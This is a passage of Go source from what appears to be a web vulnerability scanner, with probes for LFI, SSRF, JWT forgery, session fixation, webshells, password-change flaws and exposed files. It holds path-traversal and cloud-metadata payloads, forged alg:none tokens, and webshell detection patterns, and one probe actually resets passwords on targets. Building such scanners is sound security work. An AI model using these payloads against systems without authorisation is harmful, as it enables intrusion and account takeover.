		}
	}
	return out
}

// ---- 目录浏览 ----
func ProbeDirListing(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	// 对目录路径试探
	dir := u.Path
	if !strings.HasSuffix(dir, "/") {
		dir += "/"
	}
	du := *u
	du.Path = dir
	du.RawQuery = ""
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: du.String(), Timeout: opts.Timeout})
	// 必须是真实的目录索引页（Apache/nginx/IIS 自动目录列表），
	// 不能把 WCF 服务帮助页 / REST 服务文档误判成目录浏览。
	lower := strings.ToLower(resp.Body)
	if strings.Contains(lower, "?disco") || strings.Contains(lower, "bbkrest") ||
		strings.Contains(lower, "wcf") || strings.Contains(lower, "service help page") {
		return LogicFinding{}, false
	}
	dirListingEvidence := regexp.MustCompile(`(?is)(<title>\s*index of /|\[to parent directory\]|<a href="\?c=n;o=d"|<pre>\s*<a href="[^"]+">[^<]+</a>[\s\S]{0,160}\d{4}-\d{2}-\d{2})`)
	linkCount := len(regexp.MustCompile(`(?i)<a\s+href=`).FindAllString(resp.Body, -1))
	if resp.StatusCode == http.StatusOK && linkCount >= 2 && dirListingEvidence.MatchString(resp.Body) {
		return LogicFinding{
			Kind: LogicDirListing, URL: du.String(), Method: "GET",
			Title:    "目录浏览启用",
			Detail:   "Web 服务器目录浏览启用，匿名可列举目录内全部文件名/大小/时间，暴露后台模块与敏感文件。",
			Severity: "medium", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: du.String()}), Response: formatLogicResponse(resp),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 运行日志/错误日志泄露 ----
func ProbeRuntimeLog(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	paths := []string{"/data/runtime/Logs/Home/", "/data/mysql_error_trace.inc", "/runtime/log/",
		"/api/SystemFile/GetLogFiles", "/data/runtime/Logs/"}
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		reqMethod, reqBody := "GET", ""
		var resp DeepResponse
		if strings.Contains(p, "GetLogFiles") {
			reqMethod, reqBody = "POST", `{"pageIndex":1,"pageSize":1}`
			resp = client.Do(ctx, DeepRequest{Method: reqMethod, URL: u, Body: reqBody, BodyType: "json", Timeout: opts.Timeout})
		} else {
			resp = client.Do(ctx, DeepRequest{Method: reqMethod, URL: u, Timeout: opts.Timeout})
		}
		rb := decodeUnicode(resp.Body)
		// 回显闸门：本探测器的强特征正则含 mysql_error / Error: / SQLSTATE，
		// 蜜罐回显的 URL 里带着 /data/mysql_error_trace.inc 这类路径，会被直接命中。
		if bodyEchoesRequestURL(rb, u) {
			continue
		}
		rb = stripEchoedRequest(rb, u, "")
		// 通用错误页/占位页（如「运行异常，请联系管理员」）绝不是运行日志。
		if isHTMLDocument(resp) || looksLikeGenericErrorPage(resp.Body) {
			continue
		}
		// SPA/前端脚手架里的 runtime 脚本名不是运行日志；必须有实际日志/SQL/文件操作记录。
		strongLog := regexp.MustCompile(`(?i)(SQL:|SHOW COLUMNS|SELECT .* FROM|RootPath|FileName|mysql_error|操作日志|RowGuid|\[20[0-9]{2}-[0-9]{2}-[0-9]{2}[^\n]{0,30}(ERROR|WARN|INFO))`).MatchString(rb)
		if !strongLog {
			strongLog = regexp.MustCompile(`(?i)(Error:|SQLSTATE)`).MatchString(rb) && regexp.MustCompile(`(?i)(数据库|mysql|路径|FileName)`).MatchString(rb)
		}
		if resp.StatusCode == http.StatusOK && !isFrontendHTML(resp) && !isStaticResponse(resp) && strongLog {
			// 2026-12-31 口径：日志里只有内网 IP / 服务器绝对路径 / SQL 语句 / 表名不算漏洞，
			// 必须真的泄露账号口令或公民信息三要素（姓名+身份证号/手机号/银行卡号）才报。
			if ev, ok := SensitiveLeakEvidence(rb); ok {
				detail := "运行日志/文件操作记录匿名可读，泄露敏感信息：" + ev + "。"
				out = append(out, LogicFinding{
					Kind: LogicRuntimeLog, URL: u, Method: reqMethod,
					Title:    "运行/错误日志未授权泄露",
					Detail:   detail,
					Severity: "high", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: reqMethod, URL: u, Body: reqBody}), Response: formatLogicResponse(resp),
				})
				break
			}
			// 2026-12-31 补充口径：日志里出现 SQL 语句/表名 → 先标注，再顺着线索测 SQL 注入。
			//   测出注入 → SQL 注入（high）；测不出 → 只作敏感信息标注（low），不算凭据/公民信息泄露。
			if tables, queries, hasSQL := SQLExposureEvidence(rb); hasSQL {
				if hit, found := probeSQLiOnLog(ctx, client, origin, reqMethod, u, reqBody, rb, opts); found {
					out = append(out, LogicFinding{
						Kind: LogicSQLInjection, URL: hit.URL, Method: hit.Method,
						Title:    "运行日志线索串联 SQL 注入（" + hit.Field + "）",
						Detail:   hit.Detail + " 线索来源：" + u + " 暴露的 SQL 语句/表名（" + strings.Join(tables, ", ") + "）。",
						Severity: "high", StatusCode: resp.StatusCode,
						Request: hit.Req, Response: hit.Resp,
					})
					break
				}
				detail := "运行日志暴露 SQL 语句/表名（敏感信息标注）："
				if len(tables) > 0 {
					detail += "涉及表 " + strings.Join(tables, ", ") + "；"
				}
				if len(queries) > 0 {
					detail += "SQL 片段：" + strings.Join(queries, " | ") + "；"
				}
				detail += "已对该端点及日志中同源带参 URL 自动测试 SQL 注入，未确认注入。仅标注为敏感信息，不计账号口令/公民信息泄露。"
				out = append(out, LogicFinding{
					Kind: LogicSQLExposureNote, URL: u, Method: reqMethod,
					Title:    "运行日志暴露 SQL 语句/表名（敏感信息标注）",
					Detail:   detail,
					Severity: "low", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: reqMethod, URL: u, Body: reqBody}), Response: formatLogicResponse(resp),
				})
				break
			}
			continue
		}
	}
	return out
}

// ---- 源码/连接串泄露 ----
var reSourceCode = regexp.MustCompile(`(?i)(<\?php\s|<\?=\s|require_once\s*\(|\$con\s*=\s*new\s+mysqli|createUser\(|module\.exports|const\s+\w+\s*=\s*require\()`)
var reConnString = regexp.MustCompile(`(?i)(server\s*=\s*[\d.]+.*(UID|user id|password|PWD)\s*=|Data Source=.*Password=|jdbc:(mysql|oracle|sqlserver)://|connectionString\s*=)`)

// isDocExampleConn 判断命中的连接串是否只是文档示例：主机为 localhost/占位名，
// 或账号口令是 dbuser/dbpass/password 这类占位值。
func isDocExampleConn(body string) bool {
	hostRe := regexp.MustCompile(`(?i)jdbc:[a-z0-9]+://([^/?:;\s"'<>]+)`)
	for _, m := range hostRe.FindAllStringSubmatch(body, -1) {
		h := strings.ToLower(m[1])
		if h == "localhost" || h == "127.0.0.1" || h == "host" || h == "db" || h == "mysql" || h == "server" ||
			strings.HasPrefix(h, "example") || strings.HasPrefix(h, "your") || strings.HasPrefix(h, "sample") {
			return true
		}
	}
	credRe := regexp.MustCompile(`(?i)(?:user(?:name|id)?|password|passwd|pwd)\s*=\s*([^&;\s"'<>]+)`)
	placeholderRe := regexp.MustCompile(`^(dbuser|dbpass|user|pass|password|passwd|pwd|test|demo|sample|example|secret|xxx+|\*+|your_.*)$`)
	for _, m := range credRe.FindAllStringSubmatch(body, -1) {
		v := strings.ToLower(m[1])
		if placeholderRe.MatchString(v) {
			return true
		}
	}
	return false
}

func DetectSourceOrConnLeak(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 {
		return "", false
	}
	body := resp.Body
	ct := strings.ToLower(resp.Headers.Get("Content-Type"))
	// 源码当静态下载（octet-stream 或 text/plain 含 PHP/JS 源码）
	if (strings.Contains(ct, "octet-stream") || strings.Contains(ct, "text/plain")) && reSourceCode.MatchString(body) {
		// 提取实际源码中的敏感内容
		detail := "服务端源码（PHP/JS）被当静态文件下载，泄露业务逻辑与硬编码凭据。"
		// 提取数据库连接
		if m := regexp.MustCompile(`(?i)(\$con\s*=\s*new\s+mysqli\s*\([^,]+,\s*['"]([^'"]+)['"],\s*['"]([^'"]+)['"])`).FindStringSubmatch(body); m != nil {
			detail += fmt.Sprintf(" 数据库连接：%s/%s。", m[2], m[3])
		}
		// 提取连接串
		if m := regexp.MustCompile(`(?i)(jdbc:[a-z]+://[^\s"'<>]+)`).FindString(body); m != "" {
			detail += " 连接串：" + m + "。"
		}
		// 提取 require/include 的文件名（还原源码结构）
		if m := regexp.MustCompile(`(?i)(require_once|include|include_once)\s*\(\s*['"]([^'"]+)['"]`).FindStringSubmatch(body); len(m) > 1 {
			detail += " 依赖文件：" + m[2] + "。"
		}
		return detail, true
	}
	// 页面/响应明文泄露数据库连接串。文档示例（localhost / dbuser / dbpass / password
	// 这类占位值）不构成泄露——Tomcat 官方文档页里的 jdbc:mysql://localhost/... 就是这么误报的。
	if reConnString.MatchString(body) && !isDocExampleConn(body) {
		detail := "响应明文泄露数据库连接串（账号/口令/内网地址）。"
		// 提取实际连接串值
		if m := regexp.MustCompile(`(?i)(jdbc:[a-z]+://[^\s"'<>]+)`).FindString(body); m != "" {
			detail += " 连接串：" + m + "。"
		}
		if m := regexp.MustCompile(`(?i)(Data Source\s*=\s*[^;]+;User ID\s*=\s*[^;]+;Password\s*=\s*([^;]+))`).FindStringSubmatch(body); len(m) > 1 {
			detail += " 密码：" + m[1] + "。"
		}
		return detail, true
	}
	return "", false
}

// ---- 暗链/内容篡改 ----
// 正常官网大量使用 display:none 的下拉菜单、隐藏表单字段与外部 CDN 静态资源；
// 仅凭「隐藏元素 + 外链」必然误报。真正的 SEO 暗链必须指向**异域**的垃圾推广站点，
// 或在 </html> 之后（剥离 HTML 注释后）被注入异域推广链接/脚本。
var (
	reSpamAnchor = regexp.MustCompile(`(?is)<a\s+[^>]*href\s*=\s*["']?(https?://[^"'>\s]+)["']?[^>]*>([^<]{2,120})</a>`)
	// 英文词加词边界、去掉「贷款/发票/代理/排名/外链」这类正常业务词：
	// Tomcat 官方文档页里的 Java/JavaScript 链接会被裸 av 命中成「暗链」。
	reSpamKeyword = regexp.MustCompile(`(?i)(博彩|赌博|彩票|棋牌|casino|poker|betting|payday|代开发票|夜场|成人用品|porn|viagra|百家乐|娱乐城|六合彩|天天送|注册送|首存|\bav\b|\bsex\b|\bspam\b)`)
	reHTMLComment = regexp.MustCompile(`(?s)<!--.*?-->`)
)

func DetectDefacement(resp DeepResponse, reqURL string) (string, bool) {
	if resp.StatusCode != 200 || isStaticResponse(resp) {
		return "", false
	}
	body := resp.Body
	// 暗链/篡改只判定 HTML 页面；CSS/JS 里的 visibility/overflow 是正常样式。
	if !strings.Contains(strings.ToLower(body), "<html") && !regexp.MustCompile(`(?i)<(body|head|div|a|script)`).MatchString(body) {
		return "", false
	}
	pageHost := ""
	if u, err := url.Parse(reqURL); err == nil {
		pageHost = strings.ToLower(u.Hostname())
	}
	spamExternalLinks := func(text string) int {
		n := 0
		for _, m := range reSpamAnchor.FindAllStringSubmatch(text, -1) {
			u, err := url.Parse(m[1])
			if err != nil || u.Host == "" {
				continue
			}
			host := strings.ToLower(u.Hostname())
			// 同域/子域的外链是正常站内导航，不算暗链。
			if host == pageHost || strings.HasSuffix(host, "."+pageHost) || strings.HasSuffix(pageHost, "."+host) {
				continue
			}
			if reSpamKeyword.MatchString(m[2]) || reSpamKeyword.MatchString(m[1]) {
				n++
			}
		}
		return n
	}
	// 剥离 HTML 注释后再找隐藏暗链与 </html> 之后的注入，避免条件注释误判。
	clean := reHTMLComment.ReplaceAllString(body, " ")
	if spamExternalLinks(clean) > 0 {
		return "页面被植入隐藏暗链/混淆外链脚本（SEO 垃圾/内容篡改）", true
	}
	if i := strings.LastIndex(strings.ToLower(clean), "</html>"); i >= 0 && i < len(clean)-20 {
		tail := clean[i+7:]
		if spamExternalLinks(tail) >= 2 ||
			regexp.MustCompile(`(?is)<iframe[^>]*src\s*=\s*["']?https?://`).MatchString(tail) {
			return "</html> 之后被注入额外链接/脚本（内容篡改）", true
		}
	}
	return "", false
}

// ---- Webshell 后门可读 ----
var reWebshell = regexp.MustCompile(`(?i)(@eval\s*\(\s*\$_(POST|GET|REQUEST)|@preg_replace\s*\(.*/e|base64_decode\s*\(\s*\$_(POST|GET)|assert\s*\(\s*\$_(POST|GET)|\$_(POST|GET)\[.*\]\s*\)\s*;?\s*\?>|Runtime\.getRuntime\(\)\.exec|ProcessBuilder|<%\s*eval|execute\s*\(\s*request)`)

func DetectWebshell(resp DeepResponse) (string, bool) {
	if resp.StatusCode != 200 {
		return "", false
	}
	if reWebshell.MatchString(resp.Body) {
		return "上传目录存在可匿名读取的 Webshell 后门文件（一句话/图片马源码）", true
	}
	return "", false
}

// ---- 改密无旧密码校验（实际发 POST 验证，不只看表单）----
func ProbePwdChangeNoOld(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) (LogicFinding, bool) {
	for _, p := range []string{"/admin/Users/updatePwd.aspx", "/admin/updatePwd", "/api/user/updatePwd", "/admin/password"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		u := origin + p
		// 先 GET 确认表单存在新密码字段
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != http.StatusOK {
			continue
		}
		body := strings.ToLower(resp.Body)
		hasNew := regexp.MustCompile(`(txtpwd_new|txtnewpwd|newpassword|new_password|txtPwd_New|password_new)`).MatchString(body)
		hasOld := regexp.MustCompile(`(oldpwd|old_password|oldpassword|txtpwd_old|原密码|旧密码)`).MatchString(body)
		isLoginOrDeny := regexp.MustCompile(`(?i)(login|signin|sign-in|登录|登陆|access denied|forbidden|未授权|请先登录|会话失效|unauthorized)`).MatchString(body)
		if !hasNew || hasOld || isLoginOrDeny {
			continue
		}
		// 实际发 POST 改密请求（无旧密码），验证是否真的能改
		rnd, _ := randomHex(4)
		newPwd := "jwprobe_pwd_" + rnd
		postBody := fmt.Sprintf("txtpwd_new=%s", url.QueryEscape(newPwd))
		for _, field := range []string{"txtnewpwd", "newpassword", "new_password", "password_new"} {
			if regexp.MustCompile("(?i)" + field).MatchString(body) {
				postBody = field + "=" + url.QueryEscape(newPwd)
				break
			}
		}
		postResp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: postBody, BodyType: "form", Timeout: opts.Timeout})
		postBody2 := decodeUnicode(postResp.Body)
		// 必须有明确的成功响应（不能是登录页/错误页/服务器错误）
		if reAuthFailure.MatchString(postBody2) || reServerFailure.MatchString(postBody2) {
			continue
		}
		if logicLoginSucceeded(postResp) || regexp.MustCompile(`(?i)(修改成功|改密成功|password.*changed|update.*success|密码修改成功)`).MatchString(postBody2) {
			return LogicFinding{
				Kind: LogicPwdChangeNoOld, URL: u, Method: "POST",
				Title:    "改密接口无旧密码校验",
				Detail:   "匿名 POST 改密请求（无旧密码字段）成功修改密码，确认可未授权改密接管账号。",
				Severity: "high", StatusCode: postResp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: postBody, BodyType: "form"}), Response: formatLogicResponse(postResp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 任意账号创建 / 未授权写接口（无害探针证明缺鉴权，不真实写）----
func ProbeUnauthWrite(ctx context.Context, client *DeepClient, ep LogicEndpoint, base DeepResponse, opts LogicOptions) (LogicFinding, bool) {
	// 登录/注册/退出是公开认证端点，不属于写接口鉴权缺失。
	if logicAuthPath.MatchString(ep.URL) {
		return LogicFinding{}, false
	}
	// 只对写语义端点（save/add/update/create/delete/remove/edit 及常见 CRUD 资源）且基线非鉴权拒绝
	if !regexp.MustCompile(`(?i)(/save|/add|/update|/create|/delete|/remove|/edit|/new|/set|/write|/modify|/operation|/agent|/article|/record|/product|/order|/config|/menu|/link|/user|/workshop|/device)`).MatchString(ep.URL) {
		return LogicFinding{}, false
	}
	if base.StatusCode == http.StatusUnauthorized || base.StatusCode == http.StatusForbidden {
		return LogicFinding{}, false // 有鉴权，不算未授权写
	}
	// 用空/非法 body 触发业务校验错误（证明缺鉴权直达业务层），不提交合法负载避免真实写入
	req := DeepRequest{Method: "POST", URL: ep.URL, Body: "{}", BodyType: "json", Timeout: opts.Timeout}
	resp := client.Do(ctx, req)
	rb := decodeUnicode(resp.Body)
	// 静态文档/HTML 页面对 POST 同样返回 200：Tomcat /docs/config/ 文档页里的
	// 英文 "required" 会命中业务校验词，被判成写接口缺鉴权。
	if isHTMLDocument(resp) || isStaticResponse(resp) {
		return LogicFinding{}, false
	}
	// 必须出现字段级业务校验或明确成功；SYS_ERROR/服务器忙/通用异常不能证明到达业务层。
	businessValidation := regexp.MustCompile(`(?i)(不能为空|必填|必填项|格式错误|格式不正确|required|invalid (format|phone|id)|校验失败)`).MatchString(rb)
	successWrite := regexp.MustCompile(`(?i)(保存成功|添加成功|操作成功|创建成功|"success"\s*:\s*true|"isok"\s*:\s*true)`).MatchString(rb)
	if resp.StatusCode == http.StatusOK && (businessValidation || successWrite) &&
		!reAuthFailure.MatchString(rb) && (!reServerFailure.MatchString(rb) || businessValidation) {
		return LogicFinding{
			Kind: LogicUnauthWrite, URL: ep.URL, Method: "POST",
			Title:    "写接口缺失鉴权",
			Detail:   "写接口（save/add/update/delete）匿名可达并直达业务层（空负载触发业务校验而非鉴权拒绝），可未授权篡改/新增/删除数据。仅用空负载证明缺鉴权，未真实写入。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(req), Response: formatLogicResponse(resp),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 本地文件包含（LFI，只读无害文件）----
// 只认「真的把文件包含进来了」的证据：win.ini/passwd 正文，或 PHP include 报错。
var reLFIEvidence = regexp.MustCompile(`(?i)(\[fonts\]|\[extensions\]|root:.*:0:0:|failed to open stream|failed opening .{0,120} for inclusion|warning:\s*(include|require)(_once)?\(|open_basedir restriction in effect)`)

func ProbeLFI(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	q := u.Query()
	langKey := ""
	for _, k := range []string{"l", "lang", "lang_val", "file", "page", "template"} {
		if q.Get(k) != "" || regexp.MustCompile(`(?i)(lang|file|page|template)`).MatchString(k) {
			langKey = k
			break
		}
	}
	if langKey == "" {
		return LogicFinding{}, false
	}
	for _, payload := range []string{"../../../../windows/win.ini", "../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"} {
		if ctx.Err() != nil {
			return LogicFinding{}, false
		}
		nq := url.Values{}
		for k, v := range q {
			nq[k] = v
		}
		nq.Set(langKey, payload)
		nu := *u
		nu.RawQuery = nq.Encode()
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: nu.String(), Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		// 包含执行的证据：win.ini 内容 / passwd 内容 / PHP 文件包含报错。
		// 原正则里的 open_basedir / include( 会命中 phpinfo 页上的配置项名
		// （47.101.154.23 根路径本身就是 phpinfo），已改为只认包含报错特征。
		if reLFIEvidence.MatchString(rb) && (resp.StatusCode == 200 || resp.StatusCode == 500) {
			return LogicFinding{
				Kind: LogicLFI, URL: nu.String(), Method: "GET",
				Title:    "本地文件包含（LFI）",
				Detail:   "语言/文件参数未过滤被拼入 include，可包含任意本地文件（win.ini/passwd 或报错泄露路径），可升级为代码执行。仅只读证明。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: nu.String()}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- CSRF：状态变更 GET 无 CSRF 保护 ----
func ProbeCSRF(ctx context.Context, client *DeepClient, ep LogicEndpoint, opts LogicOptions) (LogicFinding, bool) {
	u, err := url.Parse(ep.URL)
	if err != nil {
		return LogicFinding{}, false
	}
	if !regexp.MustCompile(`(?i)(/save|/update|/delete|/add|/edit|/create|/remove|/set|/operation|/modify|/submit|/do)`).MatchString(u.Path) {
		return LogicFinding{}, false
	}
	resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u.String(), Timeout: opts.Timeout})
	rb := decodeUnicode(resp.Body)
	if resp.StatusCode == 200 && !looksLikeLoginOrDeny(resp) &&
		!reAuthFailure.MatchString(rb) && !reServerFailure.MatchString(rb) {
		if regexp.MustCompile(`(?i)("success"\s*:\s*true|"code"\s*:\s*(0|200)|"status"\s*:\s*(0|200)|操作成功|修改成功|删除成功|保存成功)`).MatchString(rb) {
			return LogicFinding{
				Kind: LogicCSRF, URL: u.String(), Method: "GET",
				Title:    "状态变更接口缺少 CSRF 保护",
				Detail:   "写语义端点（save/update/delete 等）通过 GET 请求即可执行状态变更，无 CSRF Token 校验，可被跨站请求伪造。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u.String()}), Response: formatLogicResponse(resp),
			}, true
		}
	}
	return LogicFinding{}, false
}

// ---- 密码重置操纵 ----
func ProbePwdReset(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	paths := []string{"/reset-password", "/api/user/reset-password", "/api/account/reset", "/password/reset", "/resetPassword", "/api/password/reset", "/findpass", "/findpass.php"}
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || isFrontendHTML(resp) {
			continue
		}
		rb := decodeUnicode(resp.Body)
		if !regexp.MustCompile(`(?i)(reset.*password|password.*reset|找回密码|重置密码|resetPassword|forgot.*password|忘记密码)`).MatchString(rb) {
			continue
		}
		// 找回密码页面本来就该公开——「页面可达」不是漏洞，报 high 属于无价值发现。
		// 只有在匿名响应里确实下发了可直接使用的重置令牌/验证码时才报。
		m := reResetTokenLeak.FindStringSubmatch(rb)
		if len(m) < 3 || rePlaceholderValue.MatchString(m[2]) {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicPwdReset, URL: u, Method: "GET",
			Title:    "密码重置令牌泄露",
			Detail:   "找回密码页在匿名响应里直接下发了可用的重置令牌/验证码（" + m[1] + "=" + maskSecret(m[2]) + "），无需邮箱或短信校验即可完成账号接管。",
			Severity: "critical", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// ---- JWT 漏洞 ----
func ProbeJWT(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	cases := []struct {
		token  string
		title  string
		detail string
		paths  []string
	}{
		{
			token:  "eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.",
			title:  "JWT 算法混淆绕过（alg:none）",
			detail: "使用 alg:none 的无签名 JWT 即可访问受保护端点并获取用户数据，JWT 签名校验被绕过，可伪造任意身份。",
			paths:  []string{"/api/user/info", "/api/user/profile", "/api/admin/info", "/api/me", "/user/info", "/profile"},
		},
		{
			token:  "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.c2VjcmV0",
			title:  "JWT 弱签名可伪造",
			detail: "使用弱密钥签名的 JWT 即可访问受保护端点，服务端未校验签名强度，可伪造任意身份。",
			paths:  []string{"/api/user/info", "/api/admin/info", "/api/me"},
		},
	}
	for _, c := range cases {
		if len(out) > 0 {
			break
		}
		for _, p := range c.paths {
			if ctx.Err() != nil {
				break
			}
			u := origin + p
			// 基线：不带任何凭据。必须先证明「这个端点本来是受保护的」，
			// 否则任何公开 JSON 端点都会被判成 JWT 绕过——生产上实测带 token
			// 与不带 token 响应字节数完全相同（均 8397 字节 SPA HTML）。
			base := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
			authed := client.Do(ctx, DeepRequest{
				Method: "GET", URL: u,
				Headers: map[string]string{"Authorization": "Bearer " + c.token},
				Timeout: opts.Timeout,
			})
			if !jwtBypassProven(authed, base) {
				continue
			}
			out = append(out, LogicFinding{
				Kind: LogicJWT, URL: u, Method: "GET",
				Title:    c.title,
				Detail:   c.detail + "（对照：无凭据请求同一端点被拒绝，携带伪造 JWT 后返回身份数据）",
				Severity: "critical", StatusCode: authed.StatusCode,
				Request:  formatLogicRequest(DeepRequest{Method: "GET", URL: u, Headers: map[string]string{"Authorization": "Bearer " + c.token}}),
				Response: formatLogicResponse(authed),
			})
			break
		}
	}
	return out
}

// ---- 会话固定 ----
//
// 判定口径（修正前是误报重灾区）：原实现只要求「返回 200 且 Set-Cookie 里没有
// sid/session/token 字样」就报会话固定。这条规则对静态页、nginx 默认页、任何
// 不下发会话的站点都成立——它证明的是「这个站不用会话」，不是「服务端接受外部
// 指定的会话 ID」。生产上 125 条 session_fixation 基本都是这么来的。
//
// 会话固定要证明的是：服务端**采纳**了攻击者指定的会话标识。因此必须看到
// 响应里出现我们注入的那个值——Set-Cookie 直接回写注入值，或响应体把它当作
// 会话标识回显。看不到就说明服务端压根没理这个参数，不构成漏洞。
func ProbeSessionFixation(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	const injected = "jwfixationprobe7731"
	for _, param := range []string{"sid", "session", "token", "jsessionid", "PHPSESSID"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + "/?" + param + "=" + injected
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || looksLikeLoginOrDeny(resp) {
			continue
		}
		rb := decodeUnicode(resp.Body)
		if reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
			continue
		}
		// 证据 1：服务端把注入值写进了会话 Cookie——这是「采纳外部会话 ID」的直接证明。
		setCookie := resp.Headers.Values("Set-Cookie")
		adopted := false
		for _, sc := range setCookie {
			if strings.Contains(sc, injected) {
				adopted = true
				break
			}
		}
		// 只在 Set-Cookie 真正回写注入值时才认定「服务端采纳」。
		// 响应体里把 ?sid=... 原样回显到 <form action> 只是 URL 参数反射，
		// 服务端并未把该值作为会话 ID 签发，不能判会话固定。
		if !adopted {
			continue
		}
		// Cookie 名必须是会话类 Cookie，避免把任意回显参数 Cookie 当成会话。
		sessionAdopted := false
		for _, sc := range setCookie {
			if !strings.Contains(sc, injected) {
				continue
			}
			name := strings.ToLower(strings.TrimSpace(strings.SplitN(sc, "=", 2)[0]))
			if regexp.MustCompile(`(?i)(sid|session|jsessionid|phpsessid|token|auth|sso|cas)`).MatchString(name) {
				sessionAdopted = true
				break
			}
		}
		if !sessionAdopted {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicSessionFix, URL: u, Method: "GET",
			Title:    "会话固定（服务端采纳外部指定的会话 ID）",
			Detail:   "向 URL 注入会话参数 " + param + "=" + injected + " 后，服务端在响应中采纳了该值作为会话标识。攻击者可构造携带指定会话 ID 的链接诱导用户访问，从而在用户登录后接管其会话。",
			Severity: "high", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// ---- SSRF ----
func ProbeSSRF(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	const ssrfPayload = "http://169.254.169.254/latest/meta-data/"
	for _, p := range []string{"/api/fetch", "/api/proxy", "/api/webhook", "/api/callback", "/api/image", "/proxy", "/fetch", "/api/download?url=", "/api/redirect?url="} {
		if ctx.Err() != nil {
			break
		}
		ssrfURL := origin + p + ssrfPayload
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: ssrfURL, Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode != 200 || looksLikeLoginOrDeny(resp) || isFrontendHTML(resp) ||
			reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
			continue
		}
		// 原实现用 `169\.254\.169\.254|10\.\d+...` 匹配响应体，会命中「蜜罐把
		// 请求 URL 原样回显」——生产上 qiji.wang:6888 就是这么报出 critical 的。
		// 必须先剥掉被回显的 URL/载荷，再只认真实元数据服务的字段名。
		if bodyEchoesRequestURL(rb, ssrfURL) {
			continue
		}
		clean := stripEchoedRequest(rb, ssrfURL, ssrfPayload)
		m := reCloudMetaEvidence.FindString(clean)
		if m == "" {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicSSRF, URL: ssrfURL, Method: "GET",
			Title:    "服务端请求伪造（SSRF）",
			Detail:   "URL 参数被服务端直接请求并回传了云元数据服务的真实字段（" + m + "），可访问内网资源/云元数据，存在 SSRF 漏洞。",
			Severity: "critical", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: ssrfURL}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// ---- 备份/配置文件暴露 ----
var logicBackupPaths = []string{
	"/.env", "/.env.local", "/.env.production", "/config.json", "/config.js", "/application.yml", "/application.properties",
	"/.bak", "/.swp", "/.old", "/~", "/backup.zip", "/backup.tar.gz", "/db.sql", "/dump.sql",
	"/config.php", "/database.yml", "/settings.py", "/.gitignore", "/composer.lock",
}

func ProbeBackupFile(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	for _, p := range logicBackupPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || len(resp.Body) < 20 {
			continue
		}
		rb := decodeUnicode(resp.Body)
		// 备份/配置文件（.env、config.json、*.sql、*.zip）永远不会是 HTML 文档。
